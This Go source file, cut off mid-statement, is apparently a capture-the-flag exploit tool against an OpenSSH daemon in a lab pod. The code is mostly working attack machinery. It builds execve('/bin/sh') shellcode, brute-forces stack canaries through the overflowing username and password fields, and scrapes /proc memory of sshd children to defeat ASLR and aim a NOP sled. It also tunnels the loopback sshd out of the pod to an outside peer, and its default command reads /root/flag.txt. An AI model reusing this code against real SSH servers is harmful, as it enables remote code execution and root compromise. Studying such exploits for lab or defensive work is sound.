// Command sneeze drives the SSH handshake directly so the username field can
// be swept byte by byte against the pod's sshd.
//
// A stack buffer overflow in sshd's username handling shows up as a connection
// reset: sshd-session dies and the listener's next child takes over.
package main

import (
	"bytes"
	"encoding/hex"
	"fmt"
	"io"
	"math/rand/v2"
	"net"
	"os"
	"os/exec"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"golang.org/x/crypto/ssh"
)

// buildPayload returns the rep3 shellcode plus its string data:
// execve("/bin/sh", ["/bin/sh", "-c", cmd], NULL) built on the stack with
// rip-relative leas, so it can sit anywhere in the buffer and still find its
// arguments. Modes that know the buffer address aim the return at the sled in
// front of it.
func buildPayload(cmd string) []byte {
	var sc []byte
	type lea3 struct {
		at  int
		off int
	}
	var leas []lea3
	addLea3 := func(off int) {
		sc = append(sc, 0x48, 0x8d, 0x05, 0, 0, 0, 0)
		leas = append(leas, lea3{at: len(sc) - 4, off: off})
		sc = append(sc, 0x50)
	}
	data := []byte{}
	addStr := func(s string) int {
		off := len(data)
		data = append(data, s...)
		data = append(data, 0)
		return off
	}
	sc = append(sc, 0x31, 0xc0, 0x50) // xor eax,eax; push rax
	offCmd := addStr(cmd)
	addLea3(offCmd)
	offC := addStr("-c")
	addLea3(offC)
	offSh := addStr("/bin/sh")
	addLea3(offSh)
	sc = append(sc, 0x48, 0x89, 0xe6) // mov rsi,rsp
	sc = append(sc, 0x48, 0x8d, 0x3d, 0, 0, 0, 0)
	leas = append(leas, lea3{at: len(sc) - 4, off: offSh})
	sc = append(sc, 0x48, 0x31, 0xd2) // xor rdx,rdx
	sc = append(sc, 0x48, 0xc7, 0xc0, 0x3b, 0x00, 0x00, 0x00)
	sc = append(sc, 0x0f, 0x05)
	for _, l := range leas {
		disp := int32(len(sc) + l.off - (l.at + 4))
		sc[l.at] = byte(disp)
		sc[l.at+1] = byte(disp >> 8)
		sc[l.at+2] = byte(disp >> 16)
		sc[l.at+3] = byte(disp >> 24)
	}
	return append(append([]byte{}, sc...), data...)
}

// fillerFor builds the overflow filler. -pad count makes byte i equal i, so a
// dumped stack word reveals its own offset from the start of the buffer;
// otherwise the pad string is repeated.
func fillerFor(pad string, n int) string {
	if pad == "count" {
		b := make([]byte, n)
		for i := range b {
			b[i] = byte(i)
		}
		return string(b)
	}
	if n <= 0 {
		return ""
	}
	return strings.Repeat(pad, n/len(pad)+1)[:n]
}

// lazyPass is an ssh.AuthMethod that builds its password bytes when the
// request is actually sent, not when the client config is assembled. That is
// what lets the first attempt create the sshd-auth child, the second read that
// child's /proc/<pid>/maps, and the rest aim at addresses it just revealed.
type lazyPass struct {
	user string
	f    func(n int) string
	n    int
	sent bool
	// conn is the connection the request is about to go out on, so a lazy
	// body can look up the sshd child serving *this* connection by its
	// ephemeral port instead of guessing which child is whose.
	conn ssh.Conn
}

func (a *lazyPass) Start(*ssh.ClientConfig, ssh.Conn, net.Addr) (string, error) {
	return "password", nil
}

// auth satisfies the unexported marker method of ssh.AuthMethod.
func (a *lazyPass) auth() {}

func (a *lazyPass) Proc(conn ssh.Conn, method string) (bool, error) {
	if a.sent {
		return false, nil
	}
	a.sent = true
	req := struct {
		Username  string
		Service   string
		Method    string
		ChangePwd bool
		Payload   []byte `ssh:"rest"`
	}{Username: a.user, Service: "ssh-connection", Method: method, Payload: ssh.Marshal(&struct{ Password string }{a.f(a.n)})}
	ok, _, err := conn.SendRequest("ssh-connection", true, ssh.Marshal(&req))
	return ok, err
}

// parseHex accepts "0x"-prefixed or bare hex, falling back to def. fmt.Sscanf
// with %x does not accept the prefix, which silently zeroed the sweep window.
func parseHex(s string, def int64) int64 {
	if s == "" {
		return def
	}
	v, err := strconv.ParseInt(s, 0, 64)
	if err != nil {
		return def
	}
	return v
}

func main() {
	host := "127.0.0.1:22"
	mode := "sweep"
	user := "root"
	pass := ""
	auth := "password"
	field := "user"
	payload := ""
	baseHex := "0x555555555000"
	tries := 16
	ntries := 12
	from, to, step := 100, 2000, 100
	pad := "A"
	shellcmd := "id"
	delayMs := 0
	head := ""
	rbpSlot := true
	afrom, ato, astep := int64(0x7ffc00000000), int64(0x7ffffffff000), int64(0x2000)
	workers := 8
	fill, padn, sledn := 600, 0, 270
	// -aimtop walks the chosen region downward from its end instead of up from
	// its start. The 1024-byte key is the most recent sizeable malloc in the
	// auth child, so it sits near the top of the brk heap, and starting there
	// covers the likely ground in the first few hundred candidates.
	aimtop := false
	// -pwlen is the total body length the candidate tail is padded out to. The
	// return slot survived at 1024 bytes and a 1080-byte password already
	// crashed, so it sits somewhere in between; one length past that band puts
	// the same qword into every slot in it, which removes the alignment axis.
	pwlen := 1024
	// -retries repeats the password attempt on the same connection, which is
	// what sshole needs: sshd consumes one prompt before the long key is
	// compared against the stored "*".
	retries := 1
	// -stride steps the candidate sweep independently of -sledn, so the slide
	// can be wider than the step. Zero keeps the old step-by-sled behaviour.
	sweepStride := int64(0)
	regionN := 0
	keyoff := int64(-1)
	childuid := -1
	// -childname keeps only children whose comm contains the given string.
	// The password packet is parsed (and overflows) in sshd-session, while
	// crypt() runs in sshd-auth, so which of the two the geometry is read
	// from decides whether the aim window is the right one.
	childname := ""
	// The shim listener and the port 22 listener are separate sshd processes,
	// and the LD_PRELOAD'd library adds a writable mapping of its own, so the
	// same chunk is not the same region index in both. -regsize picks the
	// region by size and -regfromtop by distance from the stack instead.
	regsize := int64(-1)
	regfromtop := -1
	holdhost := ""
	holdpw := "aaABCDEFGHIJK"
	probeuser := "webapp"
	// The probe and census connections log in and then sit idle, so their body
	// must be one of the lengths that survives crypt(): 1104 overflows and the
	// child is reset before the session opens. This is that other length.
	probelen := 1000
	aimfrom := int64(-1)
	// -mapband lo-sub:hi-sub picks the aim region from the child's own maps:
	// the largest anonymous writable mapping that lies between the last
	// mapping of lo-sub and the first of hi-sub. The lab shim put crypt()'s
	// key copy in a chunk between libcrypto and libz, and those libraries
	// move together with the chunk, so the band survives a re-exec.
 	mapband := ""
 	// -blind lo: read the child's memory at a known address without maps at
 	// all, and search -blindspan bytes for the marker. The auth children are
 	// root's, so maps is the only thing that fails; mem still answers.
 	blind := int64(-1)
 	blindSpan := int64(1 << 20)
	// -mode tunnel moves the SSH client off the pod. sshd only listens on
	// loopback, so the pod side keeps a pool of control connections open to us
	// and pairs each with a fresh connection to sshd. -role picks the side,
	// -peer is where the pod dials, -listen is the address each side accepts
	// on, and -pair is where the local SSH client connects. This is the bore
	// trick from the challenge tip, with us as the peer and no server to run.
	role := "pod"
	listen := "127.0.0.1:22"
	peer := ""
	pair := "127.0.0.1:2222"
	pool := 24

	cmd3 := "cat /root/flag.txt > /app/data/fc.txt"
	dictfile := ""
	winfile := "/app/data/pwfound.txt"
	args := os.Args[1:]
	for i := 0; i < len(args); i++ {
		next := func() string {
			i++
			if i < len(args) {
				return args[i]
			}
			return ""
		}
		switch args[i] {
		case "-host":
			host = next()
		case "-role":
			role = next()
		case "-listen":
			listen = next()
		case "-peer":
			peer = next()
		case "-pair":
			pair = next()
		case "-pool":
			if n, err := strconv.Atoi(next()); err == nil && n > 0 {
				pool = n
			}
		case "-mode":
			mode = next()
		case "-user":
			user = next()
		case "-pass":
			pass = next()
		case "-auth":
			auth = next()
		case "-field":
			field = next()
		case "-payload":
			payload = next()
		case "-from":
			fmt.Sscanf(next(), "%d", &from)
		case "-to":
			fmt.Sscanf(next(), "%d", &to)
		case "-step":
			fmt.Sscanf(next(), "%d", &step)
		case "-pad":
			pad = next()
		case "-regionN":
			fmt.Sscanf(next(), "%d", &regionN)
		case "-keyoff":
			fmt.Sscanf(next(), "%d", &keyoff)
		case "-childuid":
			fmt.Sscanf(next(), "%d", &childuid)
		case "-childname":
			childname = next()
		case "-aimtop":
			aimtop = next() == "yes"
		case "-retries":
			fmt.Sscanf(next(), "%d", &retries)
		case "-pwlen":
			fmt.Sscanf(next(), "%d", &pwlen)
		case "-stride":
			v, e := strconv.ParseInt(next(), 0, 64)
			if e == nil {
				sweepStride = v
			}
		case "-regsize":
			v, e := strconv.ParseInt(next(), 0, 64)
			if e == nil {
				regsize = v
			}
		case "-regfromtop":
			fmt.Sscanf(next(), "%d", &regfromtop)
		case "-holdhost":
			holdhost = next()
		case "-holdpw":
			holdpw = next()
		case "-probeuser":
			probeuser = next()
		case "-probelen":
			fmt.Sscanf(next(), "%d", &probelen)
		case "-aimfrom":
			v := next()
			if a, e := strconv.ParseInt(strings.TrimPrefix(v, "0x"), 16, 64); e == nil {
				aimfrom = a
			}
 		case "-mapband":
 			mapband = next()
 		case "-blind":
 			v := next()
 			if a, e := strconv.ParseInt(strings.TrimPrefix(v, "0x"), 16, 64); e == nil {
 				blind = a
 			}
 		case "-blindspan":
 			v, e := strconv.ParseInt(next(), 0, 64)
 			if e == nil {
 				blindSpan = v
 			}
		case "-delay":
			fmt.Sscanf(next(), "%d", &delayMs)
		case "-shell":
			shellcmd = next()
		case "-base":
			baseHex = next()
		case "-tries":
			fmt.Sscanf(next(), "%d", &tries)
		case "-ntries":
			fmt.Sscanf(next(), "%d", &ntries)
		case "-head":
			head = next()
		case "-afrom":
			afrom = parseHex(next(), afrom)
		case "-ato":
			ato = parseHex(next(), ato)
		case "-astep":
			astep = parseHex(next(), astep)
		case "-workers":
			fmt.Sscanf(next(), "%d", &workers)
		case "-fill":
			fmt.Sscanf(next(), "%d", &fill)
		case "-padn":
			fmt.Sscanf(next(), "%d", &padn)
		case "-sledn":
			fmt.Sscanf(next(), "%d", &sledn)
		case "-cmd3":
			cmd3 = next()
		case "-dictfile":
			dictfile = next()
		case "-winfile":
			winfile = next()
		case "-rbpslot":
			rbpSlot = next() == "yes"
		}
	}

	switch mode {
	case "canscan":
		// One connection carries every candidate as its own USERAUTH_REQUEST:
		// sshd-auth stays alive through all of them until one candidate
		// restores a bad stack canary. -to is the candidate count.
		filler := fillerFor(pad, from)
		prefix, err := hex.DecodeString(payload)
		if err != nil {
			fmt.Printf("bad -payload hex: %v\n", err)
			return
		}
		n := to
		if n <= 0 || n > 255 {
			n = 255
		}
		if alive(host, cfgFor(user, pass, filler, string(prefix), field, 1, n)) {
			fmt.Printf("alive n=%d filler=%d prefix=%x\n", n, from, prefix)
			return
		}
		// Find the smallest prefix [1..hi] that the child serves whole: with a
		// random canary exactly one byte value survives, so the smallest alive
		// prefix pins that value.
		lo, hi := 1, n
		for lo < hi {
			mid := (lo + hi) / 2
			if alive(host, cfgFor(user, pass, filler, string(prefix), field, 1, mid)) {
				hi = mid
				continue
			}
			lo = mid + 1
		}
		if alive(host, cfgFor(user, pass, filler, string(prefix), field, 1, lo)) {
			fmt.Printf("survivor byte=%02x\n", lo-1)
			return
		}
		fmt.Printf("no survivor below %d\n", lo)
	case "tries":
		// How many password attempts does one connection allow? Each
		// AuthMethod is one USERAUTH_REQUEST on the same sshd-auth child,
		// which shares one stack canary for the whole connection. The
		// attempts carry distinct printable passwords.
		cfg := &ssh.ClientConfig{
			User:            user,
			HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
			Timeout:         20 * time.Second,
		}
		for i := 0; i < step; i++ {
			if auth == "kbd" {
				// A slow callback keeps the child alive so its maps can be
				// read while the connection is still open.
				cfg.Auth = append(cfg.Auth, ssh.KeyboardInteractive(func(name, instruction string, questions []string, echos []bool) ([]string, error) {
					if delayMs > 0 {
						time.Sleep(time.Duration(delayMs) * time.Millisecond)
					}
					return make([]string, len(questions)), nil
				}))
				continue
			}
			cfg.Auth = append(cfg.Auth, ssh.Password(pass+fmt.Sprintf("-%d", i)))
		}
		c, err := ssh.Dial("tcp", host, cfg)
		if err != nil {
			fmt.Printf("attempts=%d %s | %s\n", step, classify(err), firstLine(err.Error()))
			return
		}
		c.Close()
		fmt.Printf("logind after %d attempts\n", step)
	case "regions":
		// One connection, two password rounds: the first carries the long
		// payload so its bytes sit in the auth child's buffer, the second is
		// the short password that keeps that child alive while a session
		// runs. Scan every writable mapping of every sshd child for the
		// marker and name the region plus the offset from its base, which is
		// the number the aim sweep is searching for. Retry the connection
		// until one gets a session, because the pass workers saturate
		// MaxStartups. Also list the regions of the first readable child so
		// the layout is known even when the marker is not found.
		pl := buildPayload(cmd3)
		buf := make([]byte, pwlen)
		for i := range buf {
			buf[i] = 0x90
		}
		mk := []byte("\x01\x02SANTAMARKER12345678")
		done := make(chan struct{})
		var listed int
		go func() {
			for {
				select {
				case <-done:
					return
				default:
				}
				for _, nm := range []string{"sshd-auth", "sshd-session", "[auth]", "[priv]", "sshd"} {
					for _, p := range sshdAuthPids(nm) {
						mp, e := os.ReadFile(fmt.Sprintf("/proc/%d/maps", p))
						if e != nil {
							continue
						}
						f, e2 := os.Open(fmt.Sprintf("/proc/%d/mem", p))
						if e2 != nil {
							continue
						}
						shown := 0
						for _, l := range strings.Split(string(mp), "\n") {
							fl := strings.Fields(l)
							if len(fl) < 2 || !strings.HasPrefix(fl[1], "rw-p") {
								continue
							}
							rg := strings.SplitN(fl[0], "-", 2)
							lo, _ := strconv.ParseInt(rg[0], 16, 64)
							hi, _ := strconv.ParseInt(rg[1], 16, 64)
							if hi <= lo || hi-lo > 256<<20 {
								continue
							}
							if listed < 3 && shown < 24 {
								fmt.Printf("REGION pid=%d comm=%s %s size=%#x\n", p, nm, fl[0], hi-lo)
								shown++
							}
							rb := make([]byte, hi-lo)
							n, _ := f.ReadAt(rb, lo)
							if n <= 0 {
								continue
							}
							if i := bytes.Index(rb[:n], mk); i >= 0 {
								fmt.Printf("HIT pid=%d want=%s region=%s lo=%#x size=%#x off=%#x addr=%#x\n",
									p, nm, fl[0], lo, hi-lo, i, lo+int64(i))
							}
						}
						if shown > 0 {
							listed++
						}
						f.Close()
					}
				}
				time.Sleep(20 * time.Millisecond)
			}
		}()
		for attempt := 0; attempt < 120; attempt++ {
			round := 0
			cfg := &ssh.ClientConfig{
				User:            user,
				HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
				Timeout:         25 * time.Second,
				Auth: []ssh.AuthMethod{
					ssh.PasswordCallback(func() (string, error) {
						round++
						if round == 1 {
							return string(append(pl, buf...))[:pwlen], nil
						}
						return pass, nil
					}),
					ssh.KeyboardInteractive(func(_, _ string, qs []string, _ []bool) ([]string, error) {
						r := make([]string, len(qs))
						for i := range r {
							r[i] = pass
						}
						return r, nil
					}),
				},
			}
			c, e := ssh.Dial("tcp", host, cfg)
			if e != nil {
				time.Sleep(150 * time.Millisecond)
				continue
			}
			s, e := c.NewSession()
			if e != nil {
				c.Close()
				time.Sleep(150 * time.Millisecond)
				continue
			}
			out, _ := s.CombinedOutput(shellcmd)
			fmt.Printf("regions shell attempt=%d: %s\n", attempt, strings.TrimSpace(string(out)))
			s.Close()
			c.Close()
			break
		}
		time.Sleep(800 * time.Millisecond)
		close(done)
	case "guess":
		// Send -step random 8-byte canary candidates after -from filler and
		// report which ones leave the child alive.
		filler := fillerFor(pad, from)
		for i := 0; i < step; i++ {
			var b [8]byte
			for j := range b {
				b[j] = byte(rand.IntN(255) + 1)
			}
			out := attempt(host, user+filler+string(b[:]), pass, auth)
			if out != "reset (crash?)" && out != "eof" {
				fmt.Printf("hit %x -> %s\n", b, out)
			}
		}
	case "canary":
		// Sweep one guessed byte after a filler of -from bytes, with -payload
		// holding the already-known low bytes as hex. A guess that leaves the
		// child alive answers "auth-fejl". -field picks username or password.
		filler := fillerFor(pad, from)
		base, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		for v := 1; v < 256; v++ {
			cand := filler + string(base) + string([]byte{byte(v)})
			u, p := user, pass
			if field == "pass" {
				p = pass + cand
			} else {
				u = user + cand
			}
			out := attempt(host, u, p, auth)
			if out != "reset (crash?)" && out != "eof" {
				fmt.Printf("pos=%d guess=%02x -> %s\n", len(base), v, out)
			}
		}
	case "rop":
		// Send filler + known canary bytes + the ROP chain, all as one
		// field value, then report how far the handshake got.
		filler := fillerFor(pad, from)
		body, err := decodeHex(payload)
		if err != nil {
			fmt.Println("payload:", err)
			return
		}
		u, p := user, pass
		if field == "pass" {
			p = pass + filler + string(body)
		} else {
			u = user + filler + string(body)
		}
		fmt.Println(attempt(host, u, p, auth))
	case "tunnel":
		// One hop out of the pod: sshd only binds loopback, so the pod side
		// keeps a pool of control connections open to us and pairs each with a
		// fresh connection to sshd. Our side accepts the SSH client locally and
		// hands it the next ready tunnel. Both directions are plain pumps, so
		// the SSH handshake sees one TCP stream.
		pump := func(a, b net.Conn) {
			var wg sync.WaitGroup
			wg.Add(2)
			go func() { defer wg.Done(); io.Copy(a, b); a.Close() }()
			go func() { defer wg.Done(); io.Copy(b, a); b.Close() }()
			wg.Wait()
		}
		if role == "local" {
			ln, err := net.Listen("tcp", listen)
			if err != nil {
				fmt.Printf("tunnel: listen %s: %v\n", listen, err)
				return
			}
			pending := make(chan net.Conn, pool)
			go func() {
				p, err := net.Listen("tcp", pair)
				if err != nil {
					fmt.Printf("tunnel: pair %s: %v\n", pair, err)
					return
				}
				fmt.Printf("tunnel: client side listening on %s\n", pair)
				for {
					l, err := p.Accept()
					if err != nil {
						continue
					}
					pending <- l
				}
			}()
			fmt.Printf("tunnel: public side listening on %s, pool %d\n", listen, pool)
			for {
				c, err := ln.Accept()
				if err != nil {
					continue
				}
				go func(c net.Conn) {
					l := <-pending
					pump(c, l)
				}(c)
			}
		}
		var live atomic.Int64
		for w := 0; w < pool; w++ {
			go func() {
				for {
					c, err := net.DialTimeout("tcp", peer, 8*time.Second)
					if err != nil {
						time.Sleep(2 * time.Second)
						continue
					}
					s, err := net.DialTimeout("tcp", listen, 5*time.Second)
					if err != nil {
						c.Close()
						time.Sleep(time.Second)
						continue
					}
					fmt.Printf("tunnel: session %d up to %s\n", live.Add(1), peer)
					pump(c, s)
					live.Add(-1)
				}
			}()
		}
		select {}
	case "heapaim":
		// The key musl's DES path copies is the cstring OpenSSH took out of the
		// packet, so it lives in the sshd-auth child's malloc heap, while the
		// overflow happens in crypt_r's stack frame. The landing address
		// therefore has to be a heap address, and the one connection can leak
		// it: every USERAUTH_REQUEST on a connection is served by the same
		// child, the first attempt's 1024-byte key is freed after crypt()
		// returns, and the next attempt reuses that very chunk, so a marker
		// scan of /proc/<pid>/mem gives the address the sled must be aimed at.
		payload := buildPayload(cmd3)
		marker := []byte("\x01\x02SANTAMARKER12345678")
		sled := bytes.Repeat([]byte{0x90}, sledn)
		stride := int64(sledn)
		if sweepStride > 0 {
			// A slide wider than the step means every address is covered and a
			// near miss still lands on a NOP instead of the shellcode's data.
			stride = sweepStride
		}
		if stride < 8 {
			stride = 8
		}
		tail := (pwlen - padn - sledn - len(payload)) &^ 7
		if tail < 8 {
			fmt.Printf("heapaim: padn=%d sledn=%d payload=%d leaves tail %d, want at least 8\n",
				padn, sledn, len(payload), tail)
			return
		}
		bodyAt := func(addr int64) string {
			var b []byte
			b = append(b, bytes.Repeat([]byte{'X'}, padn)...)
			b = append(b, sled...)
			b = append(b, payload...)
			for i := 0; i < tail/8; i++ {
				b = append(b, byte(addr), byte(addr>>8), byte(addr>>16), byte(addr>>24),
					byte(addr>>32), byte(addr>>40), byte(addr>>48), byte(addr>>56))
			}
			return string(append(marker, b...))
		}
		// probeBody is the same layout at a length that does not overflow, so the
		// probe connection survives long enough to become a session child whose
		// memory webapp can read. The marker sits at offset 0, so a shorter body
		// still puts it in the chunk the leak scan searches.
		probeBody := func() string {
			ptail := (probelen - padn - sledn - len(payload)) &^ 7
			if ptail < 8 {
				ptail = 8
			}
			var b []byte
			b = append(b, bytes.Repeat([]byte{'X'}, padn)...)
			b = append(b, sled...)
			b = append(b, payload...)
			for i := 0; i < ptail/8; i++ {
				b = append(b, 'Q', 'Q', 'Q', 'Q', 'Q', 'Q', 'Q', 'Q')
			}
			return string(append(marker, b...))
		}()
		// Candidate offsets are relative to each child's own [heap] start, so a
		// shared cursor lets reconnecting workers continue the sweep instead of
		// restarting it: the allocation sequence, and so the key's offset in the
		// heap, is the same for every child.
		var cursor int64
		limitBytes := int64(fill)
		if limitBytes <= 0 {
			limitBytes = 1 << 20
		}
		total := limitBytes / stride
		perConn := tries
		if perConn < 2 {
			perConn = 24
		}
		mark := func(format string, args ...any) {
			line := fmt.Sprintf(format, args...)
			fmt.Println(line)
			for _, p := range []string{"/tmp/heapaim.txt", "/app/data/heapaim.txt", "/dev/shm/heapaim.txt"} {
				if f, e := os.OpenFile(p, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o666); e == nil {
					fmt.Fprintln(f, line)
					f.Close()
				}
			}
		}
		var cmap sync.Map
		var conns int64
		go func() {
			for {
				time.Sleep(5 * time.Second)
				n := atomic.LoadInt64(&cursor)
				var cs []string
				cmap.Range(func(k, v any) bool {
					cs = append(cs, fmt.Sprintf("%v=%v", k, v))
					return true
				})
				fmt.Printf("heapaim progress n=%d/%d conns=%d %v\n", n, total, atomic.LoadInt64(&conns), cs)
				if n >= total {
					return
				}
			}
		}()
		// A keyboard-interactive attempt whose reply is withheld keeps one auth
		// child alive with the copy of our marker body still in its memory.
		// Without it there is frequently no live child at all when a worker
		// starts, and the leak then falls back to the region base.
		holdBody := probeBody
		holdRelease := make(chan struct{})
		go func() {
			for {
				select {
				case <-holdRelease:
					return
				default:
				}
				hdone := make(chan struct{})
				hcfg := &ssh.ClientConfig{
					User:            user,
					HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
					Timeout:         120 * time.Second,
					Auth: []ssh.AuthMethod{
						ssh.Password(holdBody),
						ssh.KeyboardInteractive(func(_, _ string, _ []string, _ []bool) ([]string, error) {
							select {
							case <-holdRelease:
							case <-hdone:
							}
							return []string{holdBody}, nil
						}),
					},
				}
				c, e := ssh.Dial("tcp", host, hcfg)
				if e != nil {
					time.Sleep(700 * time.Millisecond)
					continue
				}
				// Re-dial on a timer: a long-lived hold still answers a keyboard
				// interactive prompt, but re-running the auth path refreshes the
				// chunk the marker scan looks for.
				select {
				case <-holdRelease:
				case <-time.After(45 * time.Second):
				}
				close(hdone)
				c.Close()
			}
		}()
		time.Sleep(800 * time.Millisecond)
		// The listener to keep one connection open on, when it is not the one
		// being attacked: the shim listener's child runs as the console user, so
		// its memory can be read for the marker, while the port 22 listener's
		// child only gives up its maps.
		if holdhost != "" {
			hhost, hpw, huser := holdhost, holdpw, user
			go func() {
				hcfg := &ssh.ClientConfig{
					User:            huser,
					HostKeyCallback: func(string, net.Addr, ssh.PublicKey) error { return nil },
					Timeout:         120 * time.Second,
					Auth: []ssh.AuthMethod{
						ssh.Password(hpw),
						ssh.KeyboardInteractive(func(_, _ string, _ []string, _ []bool) ([]string, error) {
							<-holdRelease
							return []string{hpw}, nil
						}),
					},
				}
				if c, e := ssh.Dial("tcp", hhost, hcfg); e == nil {
					<-holdRelease
					c.Close()
				} else {
					mark("heapaim hold dial %s: %v", hhost, e)
				}
			}()
			time.Sleep(1200 * time.Millisecond)
		}
		var wg sync.WaitGroup
		for w := 0; w < workers; w++ {
			wg.Add(1)
			go func() {
				defer wg.Done()
				// The region is resolved once per worker, before any connection:
				// the very first crypt crashes the child, so a per-connection
				// lookup would only ever see candidate zero.
				var heapLo, heapHi int64
				aimed := false
 			resolveOnce := func() bool {
 				if aimed {
 					return true
 				}
				// -aimfrom takes the window as learned on the readable
				// listener, so no maps or memory read is needed at all: the
				// allocation sequence is the same in every child of the same
				// binary, only the ASLR base moves.
 				if aimfrom >= 0 && blind < 0 {
 					heapLo, heapHi = aimfrom, aimfrom+limitBytes
 					return true
 				}
 				// Every child of the listener is a candidate: the pre-auth
 				// session process holds the copy of our password, and which
 				// one of the children that is differs between the sshd
 				// generations, so scan each until the marker turns up.
 				cands := sshdAuthPids(childname)
 				for _, want := range []string{"[auth]", "[priv]", "sshd"} {
 					if len(cands) > 0 {
 						break
 					}
 					cands = sshdAuthPids(want)
 				}
 				if len(cands) == 0 {
 					mark("heapaim no-child-named-%s", childname)
 					cands = sshChildPids()
 				}
 				if len(cands) == 0 {
 					if p := newestAuthChild(0); p > 0 {
 						cands = []int{p}
 					}
 				}
				if len(cands) == 0 {
					mark("heapaim nopid")
					return false
				}
				// The listener's own mapping is the one memory the console can
				// always read, and a child forked before its exec shares it, so
				// keep it as a trailing candidate instead of an either/or.
				seen := map[int]bool{}
				merged := make([]int, 0, len(cands)+4)
				for _, p := range cands {
					if !seen[p] {
						seen[p] = true
						merged = append(merged, p)
					}
				}
				for _, p := range sshdAuthPids("sshd") {
					if !seen[p] {
						seen[p] = true
						merged = append(merged, p)
					}
				}
				cands = merged
				if len(cands) > 10 {
					cands = cands[:10]
				}
				dumped := false
				anyOk := false
				for _, pid := range cands {
					if childuid >= 0 {
						st, e := os.ReadFile(fmt.Sprintf("/proc/%d/status", pid))
						if e != nil || !strings.Contains(string(st),
							fmt.Sprintf("Uid:\t%d\t", childuid)) {
							continue
						}
					}
 					var mp []byte
 					// The maps file is the only thing a root child refuses, so
 					// with -blind the marker search goes straight to mem at the
 					// address the listener's own scan reported.
 					if blind >= 0 {
 						if mf, me := os.Open(fmt.Sprintf("/proc/%d/mem", pid)); me == nil {
 							buf := make([]byte, blindSpan)
 							n2, e2 := mf.ReadAt(buf, blind)
 							mf.Close()
 							if n2 >= 24 {
 								if i := bytes.Index(buf[:n2], marker); i >= 0 {
 									heapLo, heapHi = blind, blind+blindSpan
 									heapLo += int64(i) + 24 + int64(padn)
 									aimed = true
 									mark("heapaim blindleak pid=%d base=%#x off=%#x n=%d",
 										pid, blind, int64(i), n2)
 									return true
 								}
 								mark("heapaim blindmiss pid=%d n=%d", pid, n2)
 							} else {
 								mark("heapaim blindshort pid=%d n=%d err=%v", pid, n2, e2)
 							}
 						} else {
 							mark("heapaim blindmem pid=%d err=%v", pid, me)
 						}
 					}
					var merr error
					for r := 0; r < 3; r++ {
						mp, merr = os.ReadFile(fmt.Sprintf("/proc/%d/maps", pid))
						if merr == nil {
							break
						}
						time.Sleep(2 * time.Millisecond)
					}
					if merr != nil {
						mark("heapaim nomaps pid=%d err=%v", pid, merr)
						continue
					}
					// Region order is fixed: the brk heap first, then the
					// other writable mappings in address order, so -regionN
					// picks the same region in every child and the shared
					// cursor stays meaningful.
					var regs []int64
					var heapRng [2]int64
					var others [][2]int64
					for _, l := range strings.Split(string(mp), "\n") {
						f := strings.Fields(l)
						if len(f) < 2 || !strings.HasPrefix(f[1], "rw-p") {
							continue
						}
						rg := strings.SplitN(f[0], "-", 2)
						lo, _ := strconv.ParseInt(rg[0], 16, 64)
						hi, _ := strconv.ParseInt(rg[1], 16, 64)
						if hi <= lo || hi-lo > 64<<20 {
							continue
						}
						if strings.HasSuffix(l, "[heap]") {
							heapRng = [2]int64{lo, hi}
							continue
						}
						others = append(others, [2]int64{lo, hi})
					}
					if heapRng[1] > 0 {
						regs = append(regs, heapRng[0], heapRng[1])
					}
					for _, o := range others {
						regs = append(regs, o[0], o[1])
					}
					n := regionN
					if regfromtop >= 0 {
						n = len(regs)/2 - 1 - regfromtop
					}
					if regsize >= 0 {
						n = -1
						for r := 0; r+1 < len(regs); r += 2 {
							if regs[r+1]-regs[r] == regsize {
								n = r / 2
							}
						}
						if n < 0 {
							mark("heapaim noregion-by-size pid=%d want=%#x have=%d",
								pid, regsize, len(regs)/2)
							return false
						}
					}
					if n < 0 || 2*n+1 >= len(regs) {
						mark("heapaim noregion pid=%d want=%d have=%d", pid, n, len(regs)/2)
						continue
					}
					heapLo, heapHi = regs[2*n], regs[2*n+1]
					anyOk = true
					mark("heapaim region n=%d pid=%d %#x..%#x size=%#x",
						n, pid, heapLo, heapHi, heapHi-heapLo)
					if !dumped {
						dumped = true
						for r := 0; r+1 < len(regs) && r/2 < 14; r += 2 {
							mark("heapaim allregions[%d] %#x..%#x size=%#x",
								r/2, regs[r], regs[r+1], regs[r+1]-regs[r])
						}
					}
					// -mapband ignores the region index and picks the chunk by
					// where it sits among the libraries, which is the property
					// the lab measured. The memory itself is not readable in a
					// root child, so this is the only geometry available there.
					if mapband != "" {
						bl, bh, bref, bref2 := mapBandRange(string(mp), mapband)
						if bl == 0 {
							mark("heapaim noband pid=%d band=%s refs=%#x,%#x",
								pid, mapband, bref, bref2)
							continue
						}
						heapLo, heapHi = bl, bh
						aimed = true
						anyOk = true
						mark("heapaim mapband pid=%d %#x..%#x size=%#x refs=%#x,%#x",
							pid, bl, bh, bh-bl, bref, bref2)
						return true
					}
					// When a child with readable memory (a webapp listener)
					// has already told us where the copied key sits, -keyoff
					// skips the scan. Otherwise read the heap and look for the
					// marker the previous attempt left in the freed chunk.
					if keyoff >= 0 {
						heapLo += keyoff
						return true
					}
					// The child inherits the listener's heap through fork, so
					// the previous connection's copied password is still in
					// memory at a fixed offset. Search every writable mapping
					// for our marker: the lab showed the copy can live in an
					// mmap'd chunk as easily as in the brk heap, and musl moves
					// that chunk as sshbuf grows.
					mf, me := os.Open(fmt.Sprintf("/proc/%d/mem", pid))
					if me != nil {
						mark("heapaim nomem pid=%d err=%v", pid, me)
						continue
					}
					found := false
					for r := 0; r+1 < len(regs) && !found; r += 2 {
						lo, hi := regs[r], regs[r+1]
						want := hi - lo
						if want > limitBytes {
							want = limitBytes
						}
 						buf := make([]byte, want)
 						n2, e2 := mf.ReadAt(buf, lo)
 						if n2 < 24 {
 							mark("heapaim short pid=%d reg=%d n=%d err=%v", pid, r/2, n2, e2)
 							continue
 						}
 						buf = buf[:n2]
 						i := bytes.Index(buf, marker)
						if i < 0 {
							continue
						}
						// The layout is [marker][pad][sled][payload]
						// [candidate...], so the sled the return lands in
						// starts 24+padn bytes after the marker.
						delta := int64(i) + 24 + int64(padn)
						heapLo, heapHi = lo, hi
						mark("heapaim leak pid=%d regionn=%d region=%#x off=%#x delta=%#x size=%#x",
